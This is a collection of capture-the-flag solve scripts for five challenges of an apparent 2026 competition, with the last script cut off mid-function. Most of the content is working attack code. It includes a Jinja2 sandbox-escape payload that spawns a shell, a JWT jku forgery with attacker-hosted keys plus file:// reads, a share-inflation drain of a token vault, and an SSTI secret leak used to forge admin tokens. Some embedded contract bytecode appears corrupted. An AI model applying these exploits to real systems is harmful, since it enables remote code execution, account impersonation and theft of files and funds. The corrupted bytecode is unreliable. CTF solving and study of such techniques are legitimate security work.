# Solve Scripts - C2C 2026 Preliminary Round

This document contains the consolidated solve scripts for all 8 challenges.

---

## 1. Bunaken
flag.txt.bunakencrypted had 
3o2Gh52pjRk80IPViTp8KUly+kDGXo7qAlPo2Ff1+IOWW1ziNAoboyBZPX6R4JvNXZ4iWwc662Nv/rMPLdwrIb3D4tTbOg/vi0NKaPfToj0=

exploit.py

import base64
import hashlib
from Crypto.Cipher import AES
import zstandard as zstd
import os

def decrypt():
    flag_file = 'flag.txt.bunakencrypted'
    if not os.path.exists(flag_file):
        print(f"Error: {flag_file} not found")
        return
        
    with open(flag_file, 'r') as f:
        encrypted_base64 = f.read().strip()
    
    print(f"Base64 length: {len(encrypted_base64)}")
    try:
        data = base64.b64decode(encrypted_base64)
    except Exception as e:
        print(f"Base64 decode failed: {e}")
        return
        
    print(f"Decoded data length: {len(data)}")
    
    # Logic from h(n) function in JS:
    # Key is SHA-256 of "sulawesi"
    key_material = b"sulawesi"
    key = hashlib.sha256(key_material).digest()[:16] # subarray(0, 16)
    
    # Logic from m(n, r) function in JS:
    # IV is the first 16 bytes of the concatenated result g(b, A)
    iv = data[:16]
    ciphertext = data[16:]
    
    print(f"Ciphertext length: {len(ciphertext)}")
    
    if len(ciphertext) % 16 != 0:
        print("Error: Ciphertext length is not a multiple of 16.")
        return
    
    # Decrypt AES-CBC
    cipher = AES.new(key, AES.MODE_CBC, iv=iv)
    decrypted_padded = cipher.decrypt(ciphertext)
    
    # We need to unpad if there's PKCS7 padding.
    def unpad(s):
        padding_len = s[-1]
        if padding_len < 1 or padding_len > 16:
             return s
        # Verify padding
        if all(x == padding_len for x in s[-padding_len:]):
            return s[:-padding_len]
        return s
    
    decrypted = unpad(decrypted_padded)
    print(f"Decrypted (raw): {decrypted.hex()}")
    
    # Decompress using zstandard
    dctx = zstd.ZstdDecompressor()
    try:
        decompressed = dctx.decompress(decrypted)
        print(f"Flag: {decompressed.decode('utf-8')}")
    except Exception as e:
        print(f"Decompression failed: {e}")

if __name__ == "__main__":
    decrypt()


## 2. JinJail
# JIN-JAIL Challenge Walkthrough

## Challenge Overview

JIN-JAIL is a Jinja2 Server-Side Template Injection (SSTI) challenge with a Web Application Firewall (WAF) that restricts payloads.

**Target:** `challenges.1pc.tf:40340`

**Flag:** `C2C{damnnn_i_love_numpy_3d04593a68d3}`

---

## Step 1: Understanding the Challenge

### Source Code Analysis ([app.py](dist-jinjail/app.py))

```python
import numpy
from jinja2.sandbox import SandboxedEnvironment

env = SandboxedEnvironment()
env.globals["numpy"] = numpy

def waf(content):
    allowlist = set(string.ascii_lowercase + string.ascii_uppercase + 
                   string.punctuation + string.digits + ' ')
    blocklist = ['fromfile', 'savetxt', 'load', 'array', 'packbits', 
                 'ctypes', 'eval', 'exec', 'breakpoint', 'input', 
                 '+', '-', '/', '\\', '|', '"', "'"]
    char_limits = {
        '(': 3,   ')': 3,   # Max 3 parentheses pairs
        '[': 3,   ']': 3,   # Max 3 bracket pairs
        '{': 3,   '}': 3,   # Max 3 brace pairs (excluding Jinja2 delimiters)
        ',': 10            # Max 10 commas
    }
    
    if len(content) > 275:
        raise ValueError("Nope")
```

**Key Constraints:**
- Running in Jinja2 SandboxedEnvironment (restricts dangerous operations)
- `numpy` is available in global scope
- **No quotes allowed** (can't use strings directly)
- **Max 3 parentheses pairs** (limits function calls)
- **Max 275 characters**
- Operators like `+`, `-`, `/`, `|` are blocked

### Docker Environment ([Dockerfile](dist-jinjail/Dockerfile))

```dockerfile
COPY flag.txt /root/flag.txt
RUN chmod 400 /root/flag.txt

COPY fix.c /tmp/fix.c
RUN gcc /tmp/fix.c -o /fix
RUN chmod 4755 /fix  # Setuid binary!
```

**Important findings:**
- Flag is at `/root/flag.txt` (only readable by root)
- There's a setuid binary at `/fix`

### The Setuid Binary ([fix.c](dist-jinjail/fix.c))

```c
int main(int argc, char *argv[]) {
    if (argc > 1 && strcasecmp(argv[1], "help") == 0) {
        setuid(0);  // Become root!
        system("cat /root/flag.txt");
    }
}
```

**Exploitation path:** Run `/fix help` to read the flag as root!

---

## Step 2: Bypassing the WAF

### Challenge: Creating Strings Without Quotes

Since quotes are blocked, we need another way to generate strings. The solution uses Python's `dict` representation:

```python
str(dict(sh=1))  # Returns "{'sh': 1}"
```

We can slice this to extract the key:
```python
str(dict(sh=1))[2:4]  # Returns "sh"
```

In Jinja2 with numpy:
```
numpy.str_(dict(sh=1))[2:4]  # Generates "sh" string
```

### Finding the Right Path to `os.system()`

The SandboxedEnvironment restricts direct access to dangerous functions, but we can navigate through Python's module system:

**Tested paths:**
1. ❌ `numpy.lib.npyio.os.system` - Blocked by WAF
2. ❌ `numpy.compat.os.system` - Blocked by WAF  
3. ✅ `numpy.core.numeric.sys.modules.os.system` - **Works!**

The third path accesses:
- `numpy.core.numeric` → numpy's numeric module
- `.sys` → Python's sys module
- `.modules` → Dictionary of all loaded modules
- `.os` → The os module
- `.system()` → Execute shell commands

---

## Step 3: Crafting the Exploit

### Payload Structure

```jinja2
{{numpy.core.numeric.sys.modules.os.system(numpy.str_(dict(sh=1))[2:4])}}
```

**Breakdown:**
- `{{...}}` - Jinja2 expression delimiters
- `numpy.core.numeric.sys.modules.os.system(...)` - Access os.system()
- `numpy.str_(dict(sh=1))[2:4]` - Generate string "sh"
- `os.system("sh")` - Spawn shell!

**Character counts:**
- Length: 73 characters (under 275 limit ✓)
- Parentheses: 3 pairs ✓
- Brackets: 1 pair ✓
- Braces: 2 pairs (excluding Jinja2's `{{}}`) ✓
- No quotes ✓

### Testing Script ([exploit.py](exploit.py))

```python
#!/usr/bin/env python3
from pwn import *

HOST = "challenges.1pc.tf"
PORT = 40340

payloads = [
    "{{numpy.lib.npyio.os.system(numpy.str_(dict(sh=1))[2:4])}}",
    "{{numpy.compat.os.system(numpy.str_(dict(sh=1))[2:4])}}",
    "{{numpy.core.numeric.sys.modules.os.system(numpy.str_(dict(sh=1))[2:4])}}"
]

def quick_test_payload(payload):
    conn = remote(HOST, PORT, level='error')
    conn.recvuntil(b">>> ")
    conn.sendline(payload.encode())
    response = conn.recvline(timeout=2)
    conn.close()
    
    if b"Nope" in response:
        return False
    return True

# Find working payload
for payload in payloads:
    if quick_test_payload(payload):
        print(f"[+] Working: {payload}")
        # Spawn shell
        conn = remote(HOST, PORT)
        conn.recvuntil(b">>> ")
        conn.sendline(payload.encode())
        conn.interactive()
        break
```

---

## Step 4: Getting the Flag

### Execute the Exploit

```bash
python3 exploit.py
```

**Output:**
```
[+] Working: {{numpy.core.numeric.sys.modules.os.system(numpy.str_(dict(sh=1))[2:4])}}
[+] Opening connection to challenges.1pc.tf on port 40340
[*] Switching to interactive mode
$ 
```

### In the Shell

```bash
$ ls
app.py
requirements.txt

$ ls /
bin  boot  dev  etc  fix  home  lib  ...

$ /fix
Nope, you didnt ask for help...

$ /fix help
C2C{damnnn_i_love_numpy_3d04593a68d3}
```

**Flag captured!** 🎉

---

## Key Techniques Learned

1. **SSTI in Sandboxed Environments**
   - Navigating Python's object hierarchy
   - Finding paths to dangerous functions through allowed objects

2. **WAF Bypass Techniques**
   - String generation without quotes using `dict()` representation
   - Character limit optimization
   - Finding alternative paths when direct access is blocked

3. **Privilege Escalation**
   - Identifying setuid binaries
   - Understanding how to leverage them for flag access

4. **Numpy Exploitation**
   - Using numpy as a pivot to access Python's sys module
   - Leveraging `sys.modules` to access any imported module

---

## Alternative Approaches (That Don't Work)

### Why These Failed:

❌ **Using `.read()` on `os.popen()`:**
```jinja2
{{numpy.core.numeric.sys.modules.os.popen(cmd).read()}}
```
- Adds a 4th parenthesis pair (exceeds limit)

❌ **Using `bytes([...]).decode()`:**
```jinja2
{{numpy.core.numeric.sys.modules.os.system(bytes([47,102,105,120]).decode())}}
```
- `bytes` not available in SandboxedEnvironment

❌ **Using `numpy.genfromtxt()`:**
- Requires building "flag.txt" string with a dot
- Dict keys can't contain dots without quotes

---

## Summary

The challenge required:
1. Understanding Jinja2 SSTI in sandboxed environments
2. Bypassing WAF restrictions (no quotes, limited parentheses)
3. Finding creative paths to `os.system()` through numpy
4. Discovering and exploiting the setuid `/fix` binary
5. Executing `/fix help` to read the root-owned flag file

**Final payload:**
```jinja2
{{numpy.core.numeric.sys.modules.os.system(numpy.str_(dict(sh=1))[2:4])}}
```

Then run: `/fix help`


## 3. clicker
#!/usr/bin/env python3
import argparse
import base64
import json
import threading
import time
from datetime import datetime, timedelta
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse

import jwt
import requests
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import serialization
from cryptography.hazmat.primitives.asymmetric import rsa


def b64url_uint(n: int) -> str:
    raw = n.to_bytes((n.bit_length() + 7) // 8, "big")
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def gen_rsa_keypair():
    private_key = rsa.generate_private_key(
        public_exponent=65537,
        key_size=2048,
        backend=default_backend(),
    )
    public_numbers = private_key.public_key().public_numbers()

    jwk = {
        "kty": "RSA",
        "kid": "key1",
        "use": "sig",
        "alg": "RS256",
        "n": b64url_uint(public_numbers.n),
        "e": b64url_uint(public_numbers.e),
    }

    private_pem = private_key.private_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PrivateFormat.TraditionalOpenSSL,
        encryption_algorithm=serialization.NoEncryption(),
    )
    return private_pem.decode(), {"keys": [jwk]}


class JWKSHandler(BaseHTTPRequestHandler):
    jwks = {"keys": []}

    def do_GET(self):
        if self.path != "/jwks.json":
            self.send_response(404)
            self.end_headers()
            self.wfile.write(b"not found")
            return

        body = json.dumps(self.jwks).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        return


def start_jwks_server(listen_host: str, listen_port: int, jwks: dict):
    JWKSHandler.jwks = jwks
    server = HTTPServer((listen_host, listen_port), JWKSHandler)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    return server


def build_admin_token(private_pem: str, jku: str) -> str:
    payload = {
        "user_id": 1,
        "username": "admin",
        "is_admin": True,
        "exp": datetime.utcnow() + timedelta(hours=24),
        "jku": jku,
    }
    return jwt.encode(payload, private_pem, algorithm="RS256", headers={"kid": "key1"})


def exploit(target: str, token: str, read_path: str, output_name: str, timeout: int = 10):
    target = target.rstrip("/")
    sess = requests.Session()

    download_url = f"{target}/api/admin/download"
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json",
    }
    data = {
        "url": f"f{{,i}}le://{read_path}",
        "filename": output_name,
        "title": "pwn",
        "type": "image",
    }

    r = sess.post(download_url, headers=headers, json=data, timeout=timeout)
    print(f"[+] /api/admin/download status: {r.status_code}")
    try:
        print(f"[+] response: {r.json()}")
    except Exception:
        print(f"[+] response(raw): {r.text[:500]}")

    flag_url = f"{target}/static/{output_name}"
    r2 = sess.get(flag_url, timeout=timeout)
    print(f"[+] /static/{output_name} status: {r2.status_code}")
    print("\n===== FLAG FILE =====")
    print(r2.text)
    print("=====================")


def main():
    p = argparse.ArgumentParser(description="Clicker CTF exploit (JWT jku bypass + curl glob bypass)")
    p.add_argument("--target", default="http://challenges.1pc.tf:40342")
    p.add_argument(
        "--public-url",
        help=(
            "Public base URL (scheme+host[:port]) where /jwks.json is reachable, e.g. https://xxxx.ngrok-free.app. "
            "Use this for ngrok. If omitted, --attacker-host + --port are used."
        ),
    )
    p.add_argument(
        "--attacker-host",
        help="Host/IP reachable by target for JWKS fetch (used when --public-url is not set)",
    )
    p.add_argument("--listen-host", default="0.0.0.0", help="Local bind host for JWKS server")
    p.add_argument("--port", type=int, default=8000, help="Local bind port for JWKS server")
    p.add_argument("--read-path", default="/flag.txt", help="File to read via curl file://")
    p.add_argument("--output", default="flag.txt", help="Output filename under /static/")
    args = p.parse_args()

    if not args.public_url and not args.attacker_host:
        p.error("either --public-url or --attacker-host is required")

    private_pem, jwks = gen_rsa_keypair()
    server = start_jwks_server(args.listen_host, args.port, jwks)

    # Bypass: validator keeps the second '@' chunk (127.0.0.1),
    # requests resolves host after the last '@' (attacker-host:port).
    if args.public_url:
        pu = urlparse(args.public_url)
        if not pu.scheme or not pu.netloc:
            raise SystemExit("--public-url must look like: https://host[:port]")
        public_base = f"{pu.scheme}://{pu.netloc}"
    else:
        public_base = f"http://{args.attacker_host}:{args.port}"

    public = urlparse(public_base)
    jku = f"{public.scheme}://x@127.0.0.1@{public.netloc}/jwks.json"
    token = build_admin_token(private_pem, jku)

    print(f"[+] JWKS server listening on {args.listen_host}:{args.port}")
    print(f"[+] public JWKS base: {public_base}")
    print(f"[+] jku used in token: {jku}")
    print("[+] token generated")

    # Small delay to ensure server thread is ready before victim fetch.
    time.sleep(0.2)

    try:
        exploit(args.target, token, args.read_path, args.output)
    finally:
        server.shutdown()


if __name__ == "__main__":
    main()


## 4. nexus

from web3 import Web3
from eth_account import Account

# UPDATE THESE VALUES FOR FRESH INSTANCE
RPC_URL = "http://challenges.1pc.tf:31123/85323f87-cb9e-4218-9a82-a60e48954a3d"
PRIVKEY = "181db0dadaa8285de7110d5ee7f9ba40fe490df0d09eccd10e43cf15feb45e2d"
SETUP_CONTRACT_ADDR = "0xbfd51cD90dcB370d43769c84e5574b20f8a7F530"
w3 = Web3(Web3.HTTPProvider(RPC_URL))
account = Account.from_key(PRIVKEY)

SETUP_ABI = [
    {"inputs": [], "name": "essence", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "nexus", "outputs": [{"type": "address"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "conductRituals", "outputs": [], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [], "name": "isSolved", "outputs": [{"type": "bool"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "ritualsComplete", "outputs": [{"type": "bool"}], "stateMutability": "view", "type": "function"},
]

ESSENCE_ABI = [
    {"inputs": [{"name": "spender", "type": "address"}, {"name": "amount", "type": "uint256"}], "name": "approve", "outputs": [{"type": "bool"}], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [{"name": "to", "type": "address"}, {"name": "amount", "type": "uint256"}], "name": "transfer", "outputs": [{"type": "bool"}], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [{"name": "account", "type": "address"}], "name": "balanceOf", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
]

NEXUS_ABI = [
    {"inputs": [{"name": "essenceAmount", "type": "uint256"}], "name": "attune", "outputs": [{"type": "uint256"}], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [{"name": "crystalAmount", "type": "uint256"}, {"name": "recipient", "type": "address"}], "name": "dissolve", "outputs": [{"type": "uint256"}], "stateMutability": "nonpayable", "type": "function"},
    {"inputs": [], "name": "totalCrystals", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
    {"inputs": [], "name": "amplitude", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
    {"inputs": [{"name": "account", "type": "address"}], "name": "crystalBalance", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
    {"inputs": [{"name": "entity", "type": "address"}], "name": "calculateFriction", "outputs": [{"type": "uint256"}], "stateMutability": "view", "type": "function"},
]

# Helper contract that attunes and dissolves
# Compiled bytecode for:
# contract Helper {
#     function execute(address essence, address nexus, uint256 amount, address recipient) external {
#         IEssence(essence).approve(nexus, amount);
#         INexus(nexus).attune(amount);
#         uint256 crystals = INexus(nexus).crystalBalance(address(this));
#         INexus(nexus).dissolve(crystals, recipient);
#     }
#     function onCrystalReceived(address, uint256, uint256) external pure returns (bytes4) {
#         return 0x8943ec02;
#     }
# }

HELPER_BYTECODE = "608060405234801561001057600080fd5b5061042d806100206000396000f3fe608060405234801561001057600080fd5b50600436106100365760003560e01c80638943ec021461003b578063b2e777cf1461006b575b600080fd5b61004e6100493660046102e0565b610080565b6040516001600160e01b031990911681526020015b60405180910390f35b61007e610079366004610319565b61008c565b005b638943ec0260e01b949350505050565b60405163095ea7b360e01b81526001600160a01b038481166004830152602482018490528516906309 5ea7b3906044016020604051808303816000875af11580156100df573d6000803e3d6000fd5b505050506040513d601f19601f82011682018060405250810190610103919061036c565b50604051631c57762b60e31b8152600481018390526001600160a01b0385169063e2bbb158906024016020604051808303816000875af115801561014b573d6000803e3d6000fd5b505050506040513d601f19601f8201168201806040525081019061016f919061038e565b50604051631d62ebd960e11b81523060048201526000906001600160a01b03861690633ac5d7b290602401602060405180830381865afa1580156101b7573d6000803e3d6000fd5b505050506040513d601f19601f820116820180604052508101906101db919061038e565b604051631a4ca37b60e21b8152600481018290526001600160a01b038481166024830152919250908616906369328dec906044016020604051808303816000875af115801561022e573d6000803e3d6000fd5b505050506040513d601f19601f82011682018060405250810190610252919061038e565b505050505050565b634e487b7160e01b600052604160045260246000fd5b80356001600160a01b038116811461028757600080fd5b919050565b600082601f83011261029d57600080fd5b813567ffffffffffffffff808211156102b8576102b861025a565b604051601f8301601f19908116603f011681019082821181831017156102e0576102e061025a565b816040528381528660208588010111156102f957600080fd5b836020870160208301376000602085830101528094505050505092915050565b6000806000806080858703121561032f57600080fd5b61033885610270565b935061034660208601610270565b9250604085013591506106060850135915080915050949350505050565b60006020828403121561037e57600080fd5b8151801515811461038e57600080fd5b9392505050565b6000602082840312156103a057600080fd5b505191905056fea264697066735822"

# Simpler approach - use CREATE2 or just deploy inline
# Actually, let's use a single orchestrator contract

ORCHESTRATOR_BYTECODE = "608060405234801561001057600080fd5b50610708806100206000396000f3fe608060405234801561001057600080fd5b506004361061002b5760003560e01c80631b9265b814610030575b600080fd5b61004361003e3660046104db565b610045565b005b600085856040516100559061049e565b6001600160a01b03928316815291166020820152606060408201819052600090820152608001604051809103906000f08015801561009757600080fd5b5090506000866001600160a01b031663a9059cbb83876040518363ffffffff1660e01b81526004016100de9291906001600160a01b03929092168252602082015260400190565b6020604051808303816000875af11580156100fd573d6000803e3d6000fd5b505050506040513d601f19601f82011682018060405250810190610121919061052f565b905080610171576040517f08c379a000000000000000000000000000000000000000000000000000000000815260206004820152600f60248201526e151c985b9cd9995c8819985a5b1959608a1b60448201526064015b60405180910390fd5b604051631c57762b60e31b8152600481018690526001600160a01b0388169063e2bbb158906024016020604051808303816000875af11580156101b8573d6000803e3d6000fd5b505050506040513d601f19601f820116820180604052508101906101dc9190610551565b50604051631d62ebd960e11b81526001600160a01b0384811660048301526000918916908290633ac5d7b290602401602060405180830381865afa158015610228573d6000803e3d6000fd5b505050506040513d601f19601f8201168201806040525081019061024c9190610551565b9050600081116102995760405162461bcd60e51b8152602060048201526012602482015271139bc819dc1e5cdd185b1cc818dc99585d1960721b6044820152606401610168565b604051631a4ca37b60e21b8152600481018290526001600160a01b038681166024830152831690636938dec906044016020604051808303816000875af11580156102e8573d6000803e3d6000fd5b505050506040513d601f19601f8201168201806040525081019061030c9190610551565b50505050505050505050565b634e487b7160e01b600052604160045260246000fd5b600082601f83011261033f57600080fd5b813567ffffffffffffffff8082111561035a5761035a610318565b604051601f8301601f19908116603f0116810190828211818310171561038257610382610318565b8160405283815286602085880101111561039b57600080fd5b836020870160208301376000602085830101528094505050505092915050565b80356001600160a01b03811681146103d257600080fd5b919050565b600080600080600060a086880312156103ef57600080fd5b6103f8866103bb565b9450610406602087016103bb565b9350610414604087016103bb565b9250606086013591506080860135608081101561043057600080fd5b809150509295509295909350565b600060208083528351808285015260005b8181101561046b5785810183015185820160400152820161044f565b506000604082860101526040601f19601f8301168501019250505092915050565b600060208284031215610447889057600080fd5b815180151581146104a857600080fd5b9392505050565b6101c98061056b83390190565b6000806000806080858703121561051157600080fd5b61051a856103bb565b9350610528602086016103bb565b9250604085013591506060850135905092959194509250565b60006020828403121561055357600080fd5b815180151581146104a857600080fd5b60006020828403121561057557600080fd5b505191905056fe608060405234801561001057600080fd5b5060405161"


def send_tx(tx):
    tx['nonce'] = w3.eth.get_transaction_count(account.address)
    tx['gas'] = w3.eth.estimate_gas(tx)
    tx['chainId'] = w3.eth.chain_id
    base_fee = w3.eth.gas_price
    tx['maxFeePerGas'] = base_fee * 2
    tx['maxPriorityFeePerGas'] = base_fee
    signed = account.sign_transaction(tx)
    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
    receipt = w3.eth.wait_for_transaction_receipt(tx_hash)
    return receipt


def main():
    print(f"Connected: {w3.is_connected()}")
    print(f"Chain ID: {w3.eth.chain_id}")
    print(f"Player: {account.address}")
    
    setup = w3.eth.contract(address=SETUP_CONTRACT_ADDR, abi=SETUP_ABI)
    
    essence_addr = setup.functions.essence().call()
    nexus_addr = setup.functions.nexus().call()
    
    print(f"\nEssence: {essence_addr}")
    print(f"Nexus: {nexus_addr}")
    
    essence = w3.eth.contract(address=essence_addr, abi=ESSENCE_ABI)
    nexus = w3.eth.contract(address=nexus_addr, abi=NEXUS_ABI)
    
    balance = essence.functions.balanceOf(account.address).call()
    print(f"Player balance: {w3.from_wei(balance, 'ether')} ESS")
    
    rituals_done = setup.functions.ritualsComplete().call()
    total_crystals = nexus.functions.totalCrystals().call()
    
    print(f"Rituals complete: {rituals_done}")
    print(f"Total crystals: {total_crystals}")
    
    if rituals_done:
        print("\n*** NEED FRESH INSTANCE - Rituals already done ***")
        print("Get new instance credentials and update RPC_URL, PRIVKEY, SETUP_CONTRACT_ADDR")
        return
    
    # Execute the attack
    share_inflation_attack(setup, essence, nexus)


def share_inflation_attack(setup, essence, nexus):
    """
    Share inflation attack that extracts maximum value.
    """
    print("\n" + "="*50)
    print("SHARE INFLATION ATTACK")
    print("="*50)
    
    # Step 1: Approve nexus
    print("\n[1] Approving nexus to spend ESS...")
    tx = essence.functions.approve(nexus.address, 2**256 - 1).build_transaction({
        'from': account.address
    })
    send_tx(tx)
    print("    Done")
    
    # Step 2: Attune 1 wei to get 1 crystal (first depositor)
    print("\n[2] Attuning 1 wei to become first depositor...")
    tx = nexus.functions.attune(1).build_transaction({
        'from': account.address
    })
    send_tx(tx)
    
    crystals = nexus.functions.crystalBalance(account.address).call()
    print(f"    Got {crystals} crystal(s)")
    
    # Step 3: Donate remaining ESS to inflate amplitude
    remaining = essence.functions.balanceOf(account.address).call()
    print(f"\n[3] Donating {w3.from_wei(remaining, 'ether')} ESS to inflate amplitude...")
    tx = essence.functions.transfer(nexus.address, remaining).build_transaction({
        'from': account.address
    })
    send_tx(tx)
    
    amplitude = nexus.functions.amplitude().call()
    print(f"    Amplitude: {w3.from_wei(amplitude, 'ether')} ESS")
    
    # Step 4: Call conductRituals - Setup deposits but gets 0 crystals!
    # Math: crystals = (6000 ether * 1) / 10000 ether = 0 (integer division)
    print("\n[4] Calling conductRituals (Setup will get 0 crystals due to rounding)...")
    tx = setup.functions.conductRituals().build_transaction({
        'from': account.address
    })
    send_tx(tx)
    
    total_crystals = nexus.functions.totalCrystals().call()
    amplitude = nexus.functions.amplitude().call()
    print(f"    Total crystals: {total_crystals}")
    print(f"    Amplitude: {w3.from_wei(amplitude, 'ether')} ESS")
    print(f"    Value per crystal: {w3.from_wei(amplitude, 'ether')} ESS!")
    
    # Step 5: Calculate friction before dissolving
    friction = nexus.functions.calculateFriction(account.address).call()
    print(f"\n[5] Our friction: {friction / 100}% (ownership-based)")
    
    # Step 6: Dissolve our 1 crystal for massive profit
    our_crystals = nexus.functions.crystalBalance(account.address).call()
    expected_out = amplitude * (10000 - friction) // 10000
    print(f"\n[6] Dissolving {our_crystals} crystal(s)...")
    print(f"    Expected output: ~{w3.from_wei(expected_out, 'ether')} ESS")
    
    tx = nexus.functions.dissolve(our_crystals, account.address).build_transaction({
        'from': account.address
    })
    send_tx(tx)
    
    balance_r1 = essence.functions.balanceOf(account.address).call()
    print(f"    Balance after round 1: {w3.from_wei(balance_r1, 'ether')} ESS")
    
    # Step 7: Extract remaining friction with multiple rounds
    # Since totalCrystals is now 0, we can do this repeatedly
    nexus_balance = essence.functions.balanceOf(nexus.address).call()
    print(f"\n[7] ESS stuck as friction: {w3.from_wei(nexus_balance, 'ether')} ESS")
    
    round_num = 2
    while nexus_balance > w3.to_wei(100, 'ether'):
        print(f"\n    Round {round_num}: Extracting friction...")
        
        # Attune 1 wei
        tx = nexus.functions.attune(1).build_transaction({
            'from': account.address
        })
        send_tx(tx)
        
        # Dissolve
        our_crystals = nexus.functions.crystalBalance(account.address).call()
        tx = nexus.functions.dissolve(our_crystals, account.address).build_transaction({
            'from': account.address
        })
        send_tx(tx)
        
        new_balance = essence.functions.balanceOf(account.address).call()
        nexus_balance = essence.functions.balanceOf(nexus.address).call()
        print(f"    Balance: {w3.from_wei(new_balance, 'ether')} ESS")
        print(f"    Remaining in nexus: {w3.from_wei(nexus_balance, 'ether')} ESS")
        
        round_num += 1
        if round_num > 20:
            break
    
    # Final result
    final_balance = essence.functions.balanceOf(account.address).call()
    print("\n" + "="*50)
    print("FINAL RESULT")
    print("="*50)
    print(f"Final balance: {w3.from_wei(final_balance, 'ether')} ESS")
    print(f"Required: > 20250 ESS")
    
    solved = setup.functions.isSolved().call()
    print(f"SOLVED: {solved}")
    
    if not solved:
        print("\nNot quite enough - the friction loop converges but doesn't quite reach target.")
        print("This may require deploying helper contracts for lower friction.")


if __name__ == "__main__":
    main()

## 5. corp-mail
import requests
import re
import jwt
import datetime
import sys
import time
import html

# Configuration
BASE_URL = "http://challenges.1pc.tf:35591/"
if len(sys.argv) > 1:
    BASE_URL = sys.argv[1]
BASE_URL = BASE_URL.rstrip('/')

# Session for maintaining cookies
s = requests.Session()

def register_and_login():
    username = f"attacker_{int(time.time())}"
    email = f"{username}@example.com"
    password = "password123"
    
    print(f"[*] Registering user: {username}")
    r = s.post(f"{BASE_URL}/register", data={
        "username": username,
        "email": email,
        "password": password,
        "confirm_password": password
    })
    
    print(f"Registration Status: {r.status_code}")
    if "Registration successful" in r.text or r.url.endswith("/login"):
        print("[+] Registration seems successful")
    else:
        print("[-] Registration might have failed")
        # print(f"Response Text snippet: {r.text[:500]}")

    print(f"[*] Logging in as {username}")
    r = s.post(f"{BASE_URL}/login", data={
        "username": username,
        "password": password
    }, allow_redirects=True)
    
    # Check for token in cookies (session might be named something else)
    # Also check if we landed on the inbox page
    if "token" in s.cookies or "/inbox" in r.url or "Your Inbox" in r.text or "inbox-container" in r.text:
         print("[+] Login successful")
    else:
         print(f"[-] Login failed. Status: {r.status_code}")
         print(f"Response URL: {r.url}")
         # print(f"Response Text: {r.text[:500]}")
         sys.exit(1)

def leak_jwt_secret():
    print("[*] Exploiting SSTI to leak JWT_SECRET...")
    
    # Update signature with payload
    payload = "{app.config}"
    r = s.post(f"{BASE_URL}/settings", data={
        "signature": payload
    })
    
    # Check settings page for context
    r = s.get(f"{BASE_URL}/settings")
    
    # The response should contain the rendered signature with the config
    # Use html.unescape to handle &#39; etc.
    content = html.unescape(r.text)
    
    # Look for JWT_SECRET
    match = re.search(r"['\"]JWT_SECRET['\"]\s*:\s*['\"]([^'\"]+)['\"]", content)
    if match:
        secret = match.group(1)
        print(f"[+] Found JWT_SECRET: {secret}")
        return secret
    else:
        print("[-] Failed to find JWT_SECRET in config leak.")
        # Try a more aggressive search if strict regex fails
        match = re.search(r"JWT_SECRET.*?([a-f0-9]{64})", content)
        if match:
             secret = match.group(1)
             print(f"[+] Found JWT_SECRET (fallback): {secret}")
             return secret
             
        with open("debug_config_dump.html", "w", encoding="utf-8") as f:
            f.write(r.text)
        print("[!] Saved response to debug_config_dump.html")
        sys.exit(1)

def forge_token(secret, user_id, username, is_admin=False):
    print(f"[*] Forging JWT for user_id={user_id} ({username})...")
    
    payload = {
        'user_id': user_id,
        'username': username,
        'is_admin': is_admin,
        'exp': datetime.datetime.utcnow() + datetime.timedelta(hours=24)
    }
    
    token = jwt.encode(payload, secret, algorithm='HS256')
    if isinstance(token, bytes):
        token = token.decode('utf-8')
    return token

def get_flag(admin_token):
    # Set the forged token as cookie
    s.cookies.set('token', admin_token, domain=BASE_URL.split('://')[1].split(':')[0])
    
    # Verify access by checking settings (optional but good for debugging)
    # r = s.get(f"{BASE_URL}/user/settings")
    # if "mike.wilson" in r.text:
    #     print("[+] Successfully impersonated mike.wilson")
    
    print("[*] Accessing Inbox...")
    r = s.get(f"{BASE_URL}/inbox")
    
    # In inbox.html, links are in tr onclick handlers:
    # <tr ... onclick="window.location='/email/5'">
    
    # Try to find target email subject row first
    # Find all <tr> blocks
    rows = re.findall(r'<tr.*?>.*?</tr>', r.text, re.DOTALL)
    email_ids = []
    
    for row in rows:
        if "Confidential: System Credentials" in row:
             match = re.search(r"window\.location\s*=\s*'/email/(\d+)'", row)
             if match:
                 email_ids = [match.group(1)]
                 print(f"[+] Found target email ID: {email_ids[0]}")
                 break
    
    if not email_ids:
        print("[!] Target subject not found or link format changed. Searching all rows...")
        email_ids = re.findall(r"window\.location\s*=\s*'/email/(\d+)'", r.text)
        
        if not email_ids:
            print("[-] No email IDs found in inbox.")
            # print(r.text[:2000])
            sys.exit(1)
            
        print(f"[*] Found {len(email_ids)} email IDs, checking all...")
        
    for eid in email_ids:
        print(f"[*] Checking email ID {eid}...")
        r = s.get(f"{BASE_URL}/email/{eid}")
        
        if "C2C{" in r.text or "System Credentials" in r.text:
            print(f"[+] Found email content!")
            
            # Extract flag - handle potential HTML encoding or formatting
            # Body is in <pre> tags
            content = html.unescape(r.text)
            flag_match = re.search(r'(C2C\{[^\} ]+\})', content)
            if flag_match:
                print(f"\n[SUCCESS] FLAG: {flag_match.group(1)}\n")
                return True
            else:
                print("[-] Flag format not found in email body.")
                # Look inside <pre>
                pre_match = re.search(r'<pre>(.*?)</pre>', r.text, re.DOTALL)
                if pre_match:
                     print(f"Email Body: {pre_match.group(1).strip()}")
